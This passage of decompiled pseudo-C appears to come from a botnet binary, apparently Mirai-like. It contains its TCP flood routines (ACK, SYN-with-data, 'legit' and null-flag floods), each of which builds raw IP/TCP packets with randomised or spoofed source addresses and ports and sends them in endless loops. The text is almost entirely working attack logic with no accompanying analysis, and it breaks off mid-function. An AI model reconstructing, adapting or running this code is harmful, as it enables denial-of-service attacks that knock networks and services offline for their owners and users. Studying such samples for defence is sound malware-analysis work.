        *(undefined2 *)((int)pvVar24 + 4) = uVar13;
      }
      if (cVar10 != '\0') {
        rand_str((int)pvVar24 + 0x28,iVar16);
      }
      *(undefined2 *)((int)pvVar24 + 10) = 0;
      uVar13 = checksum_generic(pvVar24,0x14);
      iVar17 = *(int *)((int)pvVar14 + local_2c[0] * 0x10 + 4);
      uVar25 = iVar17 << 0x10;
      *(int *)((int)pvVar14 + local_2c[0] * 0x10 + 4) = iVar17 + 1;
      *(uint *)((int)pvVar24 + 0x18) = uVar25 >> 8 & 0xff00 | uVar25 >> 0x18;
      uVar25 = *(int *)((int)pvVar14 + local_2c[0] * 0x10 + 8) << 0x10;
      *(undefined2 *)((int)pvVar24 + 10) = uVar13;
      *(uint *)((int)pvVar24 + 0x1c) = uVar25 >> 8 & 0xff00 | uVar25 >> 0x18;
      *(undefined2 *)((int)pvVar24 + 0x24) = 0;
      uVar13 = checksum_tcpudp(pvVar24,(int)pvVar24 + 0x14,uVar18 * 0x100 >> 0x10 | uVar18 >> 0x18,
                               iVar16 + 0x14);
      *(undefined2 *)((int)pvVar24 + 0x24) = uVar13;
      __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
      *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar24 + 0x16);
      sendto(__fd,pvVar24,iVar16 + 0x28,0x4000,__addr,0x10);
      local_2c[0] = local_2c[0] + 1;
      if ((int)param_1 <= local_2c[0]) break;
      pvVar24 = (void *)puVar15[local_2c[0]];
    }
  } while( true );
}

// ---- attack_tcp_ack @ 0000b738 ----
void attack_tcp_ack(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  undefined2 uVar11;
  void *pvVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  void *pvVar21;
  uint uVar22;
  byte extraout_r3;
  byte bVar23;
  undefined4 uVar24;
  uint uVar25;
  byte *pbVar26;
  sockaddr *__addr;
  int local_8c;
  int local_2c [2];
  
  pvVar12 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar13 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar14 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar10 = attack_get_opt_int(param_3,param_4,1,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000be30);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
      sleep(1);
    } while( true );
  }
  local_2c[0] = 1;
  iVar20 = setsockopt(__fd,0,3,local_2c,4);
  if (iVar20 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  local_2c[0] = 0;
  if (param_1 == 0) {
    local_8c = iVar18 << 0x10;
  }
  else {
    local_8c = iVar18 * 0x10000;
    do {
      iVar20 = local_2c[0];
      pvVar21 = calloc(0x5e6,1);
      *(void **)((int)pvVar12 + iVar20 * 4) = pvVar21;
      pbVar26 = *(byte **)((int)pvVar12 + local_2c[0] * 4);
      *pbVar26 = *pbVar26 & 0x4f | 0x40;
      *pbVar26 = *pbVar26 & 0xf5 | 5;
      pbVar26[1] = bVar1;
      if (cVar3 != '\0') {
        pbVar26[6] = 0x40;
        pbVar26[7] = 0;
      }
      pbVar26[8] = bVar2;
      pbVar26[9] = 6;
      *(int *)(pbVar26 + 0xc) = iVar19;
      uVar24 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
      *(ushort *)(pbVar26 + 2) =
           (ushort)((uint)((local_8c + 0x280000) * 0x100) >> 0x10) |
           (ushort)(byte)((uint)(local_8c + 0x280000) >> 0x18);
      *(ushort *)(pbVar26 + 4) =
           (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
      *(undefined4 *)(pbVar26 + 0x10) = uVar24;
      *(ushort *)(pbVar26 + 0x14) =
           (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
      pbVar26[0x20] = pbVar26[0x20] & 0x5f | 0x50;
      pbVar26[0x21] = pbVar26[0x21] & 0xdf | (bVar4 & 1) << 5;
      *(uint *)(pbVar26 + 0x18) = (uint)(iVar16 << 0x18) >> 0x10 | (uint)(iVar16 << 0x10) >> 0x18;
      *(ushort *)(pbVar26 + 0x16) =
           (ushort)(((uVar15 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar15 >> 8);
      pbVar26[0x21] = pbVar26[0x21] & 0xef | (bVar5 & 1) << 4;
      pbVar26[0x21] = pbVar26[0x21] & 0xf7 | (bVar6 & 1) << 3;
      pbVar26[0x21] = pbVar26[0x21] & 0xfb | (bVar7 & 1) << 2;
      pbVar26[0x21] = pbVar26[0x21] & 0xfd | (bVar8 & 1) << 1;
      pbVar26[0x21] = bVar9 & 1 | pbVar26[0x21] & 0xfe;
      uVar11 = rand_next();
      bVar23 = extraout_r3;
      if (bVar6 != 0) {
        bVar23 = pbVar26[0x21] | 8;
      }
      *(undefined2 *)(pbVar26 + 0x22) = uVar11;
      if (bVar6 != 0) {
        pbVar26[0x21] = bVar23;
      }
      rand_str(pbVar26 + 0x28,iVar18);
      local_2c[0] = local_2c[0] + 1;
    } while (local_2c[0] < (int)param_1);
  }
  do {
    do {
      local_2c[0] = 0;
    } while (param_1 == 0);
    do {
      iVar20 = local_2c[0] * 0x18 + param_2;
      pvVar21 = *(void **)((int)pvVar12 + local_2c[0] * 4);
      if (*(byte *)(iVar20 + 0x14) < 0x20) {
        uVar25 = *(uint *)(iVar20 + 0x10);
        uVar22 = rand_next();
        uVar22 = (uVar25 >> 0x18 | (uVar25 & 0xff0000) >> 8 | (uVar25 & 0xff00) << 8 |
                 uVar25 << 0x18) + (uVar22 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
        *(uint *)((int)pvVar21 + 0x10) =
             uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 | uVar22 * 0x1000000
        ;
      }
      if (iVar19 == -1) {
        uVar24 = rand_next();
        *(undefined4 *)((int)pvVar21 + 0xc) = uVar24;
      }
      if ((uVar13 & 0xffff) == 0xffff) {
        uVar11 = rand_next();
        *(undefined2 *)((int)pvVar21 + 4) = uVar11;
      }
      if ((uVar14 & 0xffff) == 0xffff) {
        uVar11 = rand_next();
        *(undefined2 *)((int)pvVar21 + 0x14) = uVar11;
      }
      if ((uVar15 & 0xffff) == 0xffff) {
        uVar11 = rand_next();
        *(undefined2 *)((int)pvVar21 + 0x16) = uVar11;
      }
      if (iVar16 == 0xffff) {
        uVar24 = rand_next();
        *(undefined4 *)((int)pvVar21 + 0x18) = uVar24;
      }
      if (iVar17 == 0xffff) {
        uVar24 = rand_next();
        *(undefined4 *)((int)pvVar21 + 0x1c) = uVar24;
      }
      if (cVar10 != '\0') {
        rand_str((int)pvVar21 + 0x28,iVar18);
      }
      *(undefined2 *)((int)pvVar21 + 10) = 0;
      uVar11 = checksum_generic(pvVar21,0x14);
      *(undefined2 *)((int)pvVar21 + 10) = uVar11;
      *(undefined2 *)((int)pvVar21 + 0x24) = 0;
      uVar11 = checksum_tcpudp(pvVar21,(int)pvVar21 + 0x14,
                               (local_8c + 0x140000U) * 0x100 >> 0x10 | local_8c + 0x140000U >> 0x18
                               ,iVar18 + 0x14);
      *(undefined2 *)((int)pvVar21 + 0x24) = uVar11;
      __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
      *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar21 + 0x16);
      sendto(__fd,pvVar21,iVar18 + 0x28,0x4000,__addr,0x10);
      local_2c[0] = local_2c[0] + 1;
    } while (local_2c[0] < (int)param_1);
  } while( true );
}

// ---- attack_tcp_syndata @ 0000be34 ----
void attack_tcp_syndata(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  undefined2 uVar11;
  void *pvVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  void *pvVar21;
  uint uVar22;
  undefined4 uVar23;
  uint uVar24;
  byte *pbVar25;
  sockaddr *__addr;
  int local_9c;
  int local_2c [2];
  
  pvVar12 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar13 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar14 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,1);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar10 = attack_get_opt_int(param_3,param_4,1,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000c508);
  __fd = socket(2,3,6);
  if (__fd == -1) {
    do {
      sleep(1);
      sleep(1);
    } while( true );
  }
  local_2c[0] = 1;
  iVar20 = setsockopt(__fd,0,3,local_2c,4);
  if (iVar20 == -1) {
    close(__fd);
    do {
      sleep(1);
    } while( true );
  }
  local_2c[0] = 0;
  if (param_1 == 0) {
    local_9c = iVar18 << 0x10;
  }
  else {
    local_9c = iVar18 * 0x10000;
    do {
      iVar20 = local_2c[0];
      pvVar21 = calloc(0x5e6,1);
      *(void **)((int)pvVar12 + iVar20 * 4) = pvVar21;
      pbVar25 = *(byte **)((int)pvVar12 + local_2c[0] * 4);
      *pbVar25 = *pbVar25 & 0x4f | 0x40;
      *pbVar25 = *pbVar25 & 0xf5 | 5;
      pbVar25[1] = bVar1;
      if (cVar3 != '\0') {
        pbVar25[6] = 0x40;
        pbVar25[7] = 0;
      }
      pbVar25[8] = bVar2;
      pbVar25[9] = 6;
      *(int *)(pbVar25 + 0xc) = iVar19;
      uVar23 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
      *(ushort *)(pbVar25 + 2) =
           (ushort)((uint)((local_9c + 0x280000) * 0x100) >> 0x10) |
           (ushort)(byte)((uint)(local_9c + 0x280000) >> 0x18);
      *(ushort *)(pbVar25 + 4) =
           (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
      *(undefined4 *)(pbVar25 + 0x10) = uVar23;
      *(ushort *)(pbVar25 + 0x14) =
           (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
      pbVar25[0x20] = pbVar25[0x20] & 0x5f | 0x50;
      pbVar25[0x21] = pbVar25[0x21] & 0xdf | (bVar4 & 1) << 5;
      *(uint *)(pbVar25 + 0x18) = (uint)(iVar16 << 0x18) >> 0x10 | (uint)(iVar16 << 0x10) >> 0x18;
      *(ushort *)(pbVar25 + 0x16) =
           (ushort)(((uVar15 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar15 >> 8);
      pbVar25[0x21] = pbVar25[0x21] & 0xef | (bVar5 & 1) << 4;
      pbVar25[0x21] = pbVar25[0x21] & 0xf7 | (bVar6 & 1) << 3;
      pbVar25[0x21] = pbVar25[0x21] & 0xfb | (bVar7 & 1) << 2;
      pbVar25[0x21] = pbVar25[0x21] & 0xfd | (bVar8 & 1) << 1;
      pbVar25[0x21] = bVar9 & 1 | pbVar25[0x21] & 0xfe;
      uVar11 = rand_next();
      *(undefined2 *)(pbVar25 + 0x22) = uVar11;
      rand_str(pbVar25 + 0x28,iVar18);
      local_2c[0] = local_2c[0] + 1;
    } while (local_2c[0] < (int)param_1);
  }
  do {
    do {
      local_2c[0] = 0;
    } while (param_1 == 0);
    do {
      iVar20 = local_2c[0] * 0x18 + param_2;
      pvVar21 = *(void **)((int)pvVar12 + local_2c[0] * 4);
      if (*(byte *)(iVar20 + 0x14) < 0x20) {
        uVar24 = *(uint *)(iVar20 + 0x10);
        uVar22 = rand_next();
        uVar22 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                 uVar24 << 0x18) + (uVar22 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14));
        *(uint *)((int)pvVar21 + 0x10) =
             uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 | uVar22 * 0x1000000
        ;
      }
      if (iVar19 == -1) {
        uVar23 = rand_next();
        *(undefined4 *)((int)pvVar21 + 0xc) = uVar23;
      }
      if ((uVar13 & 0xffff) == 0xffff) {
        uVar11 = rand_next();
        *(undefined2 *)((int)pvVar21 + 4) = uVar11;
      }
      if ((uVar14 & 0xffff) == 0xffff) {
        uVar11 = rand_next();
        *(undefined2 *)((int)pvVar21 + 0x14) = uVar11;
      }
      if ((uVar15 & 0xffff) == 0xffff) {
        uVar11 = rand_next();
        *(undefined2 *)((int)pvVar21 + 0x16) = uVar11;
      }
      if (iVar16 == 0xffff) {
        uVar23 = rand_next();
        *(undefined4 *)((int)pvVar21 + 0x18) = uVar23;
      }
      if (iVar17 == 0xffff) {
        uVar23 = rand_next();
        *(undefined4 *)((int)pvVar21 + 0x1c) = uVar23;
      }
      if (cVar10 != '\0') {
        rand_str((int)pvVar21 + 0x28,iVar18);
      }
      *(undefined2 *)((int)pvVar21 + 10) = 0;
      uVar11 = checksum_generic(pvVar21,0x14);
      *(undefined2 *)((int)pvVar21 + 10) = uVar11;
      *(undefined2 *)((int)pvVar21 + 0x24) = 0;
      uVar11 = checksum_tcpudp(pvVar21,(int)pvVar21 + 0x14,
                               (local_9c + 0x140000U) * 0x100 >> 0x10 | local_9c + 0x140000U >> 0x18
                               ,iVar18 + 0x14);
      *(undefined2 *)((int)pvVar21 + 0x24) = uVar11;
      __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
      *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar21 + 0x16);
      sendto(__fd,pvVar21,iVar18 + 0x28,0x4000,__addr,0x10);
      local_2c[0] = local_2c[0] + 1;
    } while (local_2c[0] < (int)param_1);
  } while( true );
}

// ---- attack_tcp_legit @ 0000c50c ----
void attack_tcp_legit(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  char cVar10;
  undefined2 uVar11;
  void *pvVar12;
  uint uVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int __fd;
  int iVar20;
  void *pvVar21;
  uint uVar22;
  byte extraout_r3;
  byte bVar23;
  undefined4 uVar24;
  uint uVar25;
  byte *pbVar26;
  sockaddr *__addr;
  int local_8c;
  int local_2c [2];
  
  pvVar12 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar13 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,0);
  uVar14 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar15 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar17 = attack_get_opt_int(param_3,param_4,0x12,0xffff);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,1);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar18 = attack_get_opt_int(param_3,param_4,0,0x200);
  cVar10 = attack_get_opt_int(param_3,param_4,1,1);
  iVar19 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000cc00);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar20 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar20 != -1) {
      local_2c[0] = 0;
      if (param_1 == 0) {
        local_8c = iVar18 << 0x10;
      }
      else {
        local_8c = iVar18 * 0x10000;
        do {
          iVar20 = local_2c[0];
          pvVar21 = calloc(0x5e6,1);
          *(void **)((int)pvVar12 + iVar20 * 4) = pvVar21;
          pbVar26 = *(byte **)((int)pvVar12 + local_2c[0] * 4);
          *pbVar26 = *pbVar26 & 0x4f | 0x40;
          *pbVar26 = *pbVar26 & 0xf5 | 5;
          pbVar26[1] = bVar1;
          if (cVar3 != '\0') {
            pbVar26[6] = 0x40;
            pbVar26[7] = 0;
          }
          pbVar26[8] = bVar2;
          pbVar26[9] = 6;
          *(int *)(pbVar26 + 0xc) = iVar19;
          uVar24 = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          *(ushort *)(pbVar26 + 2) =
               (ushort)((uint)((local_8c + 0x280000) * 0x100) >> 0x10) |
               (ushort)(byte)((uint)(local_8c + 0x280000) >> 0x18);
          *(ushort *)(pbVar26 + 4) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar13 >> 8);
          *(undefined4 *)(pbVar26 + 0x10) = uVar24;
          *(ushort *)(pbVar26 + 0x14) =
               (ushort)(((uVar14 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar14 >> 8);
          pbVar26[0x20] = pbVar26[0x20] & 0x5f | 0x50;
          pbVar26[0x21] = pbVar26[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(uint *)(pbVar26 + 0x18) =
               (uint)(iVar16 << 0x18) >> 0x10 | (uint)(iVar16 << 0x10) >> 0x18;
          *(ushort *)(pbVar26 + 0x16) =
               (ushort)(((uVar15 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar15 >> 8);
          pbVar26[0x21] = pbVar26[0x21] & 0xef | (bVar5 & 1) << 4;
          pbVar26[0x21] = pbVar26[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar26[0x21] = pbVar26[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar26[0x21] = pbVar26[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar26[0x21] = bVar9 & 1 | pbVar26[0x21] & 0xfe;
          uVar11 = rand_next();
          bVar23 = extraout_r3;
          if (bVar6 != 0) {
            bVar23 = pbVar26[0x21] | 8;
          }
          *(undefined2 *)(pbVar26 + 0x22) = uVar11;
          if (bVar6 != 0) {
            pbVar26[0x21] = bVar23;
          }
          rand_str(pbVar26 + 0x28,iVar18);
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar20 = local_2c[0] * 0x18 + param_2;
            pvVar21 = *(void **)((int)pvVar12 + local_2c[0] * 4);
            if (*(byte *)(iVar20 + 0x14) < 0x20) {
              uVar25 = *(uint *)(iVar20 + 0x10);
              uVar22 = rand_next();
              uVar22 = (uVar25 >> 0x18 | (uVar25 & 0xff0000) >> 8 | (uVar25 & 0xff00) << 8 |
                       uVar25 << 0x18) + (uVar22 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar21 + 0x10) =
                   uVar22 >> 0x18 | (uVar22 & 0xff0000) >> 8 | (uVar22 & 0xff00) << 8 |
                   uVar22 * 0x1000000;
            }
            if (iVar19 == -1) {
              uVar24 = rand_next();
              *(undefined4 *)((int)pvVar21 + 0xc) = uVar24;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar11 = rand_next();
              *(undefined2 *)((int)pvVar21 + 4) = uVar11;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar11 = rand_next();
              *(undefined2 *)((int)pvVar21 + 0x14) = uVar11;
            }
            if ((uVar15 & 0xffff) == 0xffff) {
              uVar11 = rand_next();
              *(undefined2 *)((int)pvVar21 + 0x16) = uVar11;
            }
            if (iVar16 == 0xffff) {
              uVar24 = rand_next();
              *(undefined4 *)((int)pvVar21 + 0x18) = uVar24;
            }
            if (iVar17 == 0xffff) {
              uVar24 = rand_next();
              *(undefined4 *)((int)pvVar21 + 0x1c) = uVar24;
            }
            if (cVar10 != '\0') {
              rand_str((int)pvVar21 + 0x28,iVar18);
            }
            *(undefined2 *)((int)pvVar21 + 10) = 0;
            uVar11 = checksum_generic(pvVar21,0x14);
            *(undefined2 *)((int)pvVar21 + 10) = uVar11;
            *(undefined2 *)((int)pvVar21 + 0x24) = 0;
            uVar11 = checksum_tcpudp(pvVar21,(int)pvVar21 + 0x14,
                                     (local_8c + 0x140000U) * 0x100 >> 0x10 |
                                     local_8c + 0x140000U >> 0x18,iVar18 + 0x14);
            *(undefined2 *)((int)pvVar21 + 0x24) = uVar11;
            __addr = (sockaddr *)(local_2c[0] * 0x18 + param_2);
            *(undefined2 *)__addr->sa_data = *(undefined2 *)((int)pvVar21 + 0x16);
            sendto(__fd,pvVar21,iVar18 + 0x28,0x4000,__addr,0x10);
            local_2c[0] = local_2c[0] + 1;
          } while (local_2c[0] < (int)param_1);
        } while (param_1 != 0);
      } while( true );
    }
    close(__fd);
  }
  return;
}

// ---- attack_tcp_null @ 0000cc04 ----
void attack_tcp_null(size_t param_1,int param_2,undefined4 param_3,undefined4 param_4)

{
  byte bVar1;
  byte bVar2;
  char cVar3;
  byte bVar4;
  byte bVar5;
  byte bVar6;
  byte bVar7;
  byte bVar8;
  byte bVar9;
  undefined2 uVar10;
  void *pvVar11;
  uint uVar12;
  uint uVar13;
  uint uVar14;
  int iVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int __fd;
  int iVar19;
  uint uVar20;
  void *pvVar21;
  undefined4 uVar22;
  byte *pbVar23;
  size_t __n;
  uint uVar24;
  sockaddr *__addr;
  undefined1 auStack_3c [16];
  int local_2c [2];
  
  pvVar11 = calloc(param_1,4);
  bVar1 = attack_get_opt_int(param_3,param_4,2,0);
  uVar12 = attack_get_opt_int(param_3,param_4,3,0xffff);
  bVar2 = attack_get_opt_int(param_3,param_4,4,0x40);
  cVar3 = attack_get_opt_int(param_3,param_4,5,1);
  uVar13 = attack_get_opt_int(param_3,param_4,6,0xffff);
  uVar14 = attack_get_opt_int(param_3,param_4,7,0xffff);
  iVar15 = attack_get_opt_int(param_3,param_4,0x11,0xffff);
  iVar16 = attack_get_opt_int(param_3,param_4,0x12,0);
  bVar4 = attack_get_opt_int(param_3,param_4,0xb,0);
  bVar5 = attack_get_opt_int(param_3,param_4,0xc,0);
  bVar6 = attack_get_opt_int(param_3,param_4,0xd,0);
  bVar7 = attack_get_opt_int(param_3,param_4,0xe,0);
  bVar8 = attack_get_opt_int(param_3,param_4,0xf,0);
  bVar9 = attack_get_opt_int(param_3,param_4,0x10,0);
  iVar17 = attack_get_opt_int(param_3,param_4,0x27,0);
  iVar18 = attack_get_opt_ip(param_3,param_4,0x19,*DAT_0000d398);
  __fd = socket(2,3,6);
  if (__fd != -1) {
    local_2c[0] = 1;
    iVar19 = setsockopt(__fd,0,3,local_2c,4);
    if (iVar19 != -1) {
      uVar20 = rand_next();
      rand_alphastr(auStack_3c,
                    uVar20 + (uint)((ulonglong)uVar20 * (ulonglong)DAT_0000d39c >> 0x22) * -0xd + 3)
      ;
      auStack_3c[uVar13 * 0x10000] = 0;
      local_2c[0] = 0;
      if (param_1 != 0) {
        uVar20 = ((uVar14 & 0xffff) << 0x18) >> 0x10 | (uVar14 << 0x10) >> 0x18;
        do {
          iVar19 = local_2c[0];
          pvVar21 = calloc(0xffff,1);
          *(void **)((int)pvVar11 + iVar19 * 4) = pvVar21;
          pbVar23 = *(byte **)((int)pvVar11 + local_2c[0] * 4);
          *pbVar23 = *pbVar23 & 0x4f | 0x40;
          *pbVar23 = *pbVar23 & 0xf5 | 5;
          pbVar23[1] = bVar1;
          if (iVar17 == 1) {
            pbVar23[2] = 0;
            pbVar23[3] = 0x2c;
          }
          else {
            pbVar23[2] = 0;
            pbVar23[3] = 0x3c;
          }
          *(ushort *)(pbVar23 + 4) =
               (ushort)(((uVar12 & 0xffff) << 0x18) >> 0x10) | (ushort)(byte)(uVar12 >> 8);
          if (cVar3 != '\0') {
            pbVar23[6] = 0x40;
            pbVar23[7] = 0;
          }
          pbVar23[8] = bVar2;
          pbVar23[9] = 6;
          *(int *)(pbVar23 + 0xc) = iVar18;
          *(undefined4 *)(pbVar23 + 0x10) = *(undefined4 *)(local_2c[0] * 0x18 + param_2 + 0x10);
          pbVar23[0x20] = pbVar23[0x20] & 0xaf | 0xa0;
          pbVar23[0x21] = pbVar23[0x21] & 0xdf | (bVar4 & 1) << 5;
          *(short *)(pbVar23 + 0x16) = (short)uVar20;
          *(ushort *)(pbVar23 + 0x14) =
               (ushort)(((uVar13 & 0xffff) << 0x18) >> 0x10) |
               (ushort)(byte)(uVar13 * 0x10000 >> 0x18);
          *(uint *)(pbVar23 + 0x18) =
               (uint)(iVar15 << 0x18) >> 0x10 | (uint)(iVar15 << 0x10) >> 0x18;
          uVar24 = uVar20;
          if (iVar17 != 1) {
            uVar24 = (uint)pbVar23[0x21];
          }
          if (iVar17 != 1) {
            pbVar23[0x21] = (byte)uVar24 & 0xef | (bVar5 & 1) << 4;
          }
          else {
            pbVar23[0x21] = pbVar23[0x21] | 0x10;
          }
          pbVar23[0x21] = pbVar23[0x21] & 0xf7 | (bVar6 & 1) << 3;
          pbVar23[0x21] = pbVar23[0x21] & 0xfb | (bVar7 & 1) << 2;
          pbVar23[0x21] = pbVar23[0x21] & 0xfd | (bVar8 & 1) << 1;
          pbVar23[0x21] = bVar9 & 1 | pbVar23[0x21] & 0xfe;
          pbVar23[0x28] = 2;
          pbVar23[0x29] = 4;
          uVar24 = rand_next();
          iVar19 = ((uVar24 & 0xf) + 0x578) * 0x10000;
          *(ushort *)(pbVar23 + 0x2a) =
               (ushort)((uint)iVar19 >> 8) | (ushort)(byte)((uint)iVar19 >> 0x18);
          pbVar23[0x2e] = 8;
          pbVar23[0x2f] = 10;
          pbVar23[0x2c] = 4;
          pbVar23[0x2d] = 2;
          uVar22 = rand_next();
          pbVar23[0x3a] = 3;
          pbVar23[0x38] = 1;
          pbVar23[0x39] = 3;
          pbVar23[0x34] = 0;
          pbVar23[0x35] = 0;
          pbVar23[0x36] = 0;
          pbVar23[0x37] = 0;
          *(undefined4 *)(pbVar23 + 0x30) = uVar22;
          pbVar23[0x3b] = 6;
          local_2c[0] = local_2c[0] + 1;
        } while (local_2c[0] < (int)param_1);
      }
      do {
        do {
        } while (param_1 == 0);
        do {
          local_2c[0] = 0;
          do {
            iVar19 = local_2c[0] * 0x18 + param_2;
            pvVar21 = *(void **)((int)pvVar11 + local_2c[0] * 4);
            if (*(byte *)(iVar19 + 0x14) < 0x20) {
              uVar24 = *(uint *)(iVar19 + 0x10);
              uVar20 = rand_next();
              uVar20 = (uVar24 >> 0x18 | (uVar24 & 0xff0000) >> 8 | (uVar24 & 0xff00) << 8 |
                       uVar24 << 0x18) + (uVar20 >> *(sbyte *)(local_2c[0] * 0x18 + param_2 + 0x14))
              ;
              *(uint *)((int)pvVar21 + 0x10) =
                   uVar20 >> 0x18 | (uVar20 & 0xff0000) >> 8 | (uVar20 & 0xff00) << 8 |
                   uVar20 * 0x1000000;
            }
            if (iVar18 == -1) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar21 + 0xc) = uVar22;
            }
            if ((uVar12 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar21 + 4) = uVar10;
            }
            if ((uVar13 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar21 + 0x14) = uVar10;
            }
            if ((uVar14 & 0xffff) == 0xffff) {
              uVar10 = rand_next();
              *(undefined2 *)((int)pvVar21 + 0x16) = uVar10;
            }
            if (iVar15 == 0xffff) {
              uVar22 = rand_next();
              *(undefined4 *)((int)pvVar21 + 0x18) = uVar22;
            }
            if (iVar16 == 0xffff) {
